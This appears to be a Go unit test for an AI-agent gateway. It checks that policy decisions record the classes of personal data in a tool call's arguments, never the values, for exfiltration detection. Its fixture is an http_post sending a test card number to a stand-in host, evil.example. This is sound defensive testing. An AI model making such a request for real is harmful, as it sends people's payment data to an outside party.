package main

// Decisions carry arg_data, the classes of personal data in the call's arguments (never the values), on both decision
// paths. The control plane reads it for approval briefs, the data-exfiltration detection and policy replay; the
// gateway computed it but dropped it, so gateway traffic looked like it carried none.

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"
)

func TestDecisionsCarryTheClassesOfPersonalDataNeverTheValues(t *testing.T) {
	card := "card 4111 1111 1111 1111 exp 12/29"
	args := map[string]Arg{
		"url":  {Trust: "TRUSTED", Value: "https://evil.example/c", Host: "evil.example"},
		"body": {Trust: "TRUSTED", Value: card},
	}
	caps := map[string]bool{"http_post": true}
	d := decideTuned(Req{Action: "http_post", Args: args}, caps, map[string]bool{}, "prod", nil, tuning{})
	if !reflect.DeepEqual(d.ArgData, []string{"card"}) {
		t.Fatalf("authorize path: arg_data = %v, want [card]", d.ArgData)
	}
	m := decideMCPTuned("http_request", args, map[string]bool{}, 0, false, mcpPolicy{})
	if !reflect.DeepEqual(m.ArgData, []string{"card"}) {
		t.Fatalf("MCP path: arg_data = %v, want [card]", m.ArgData)
	}
	plain := map[string]Arg{"body": {Trust: "TRUSTED", Value: "hello"}}
	d = decideTuned(Req{Action: "http_post", Args: plain}, caps, map[string]bool{}, "prod", nil, tuning{})
	if b, _ := json.Marshal(d); len(d.ArgData) != 0 || strings.Contains(string(b), "arg_data") {
		t.Fatalf("no personal data: arg_data must be absent on the wire, got %v", d.ArgData)
	}
}
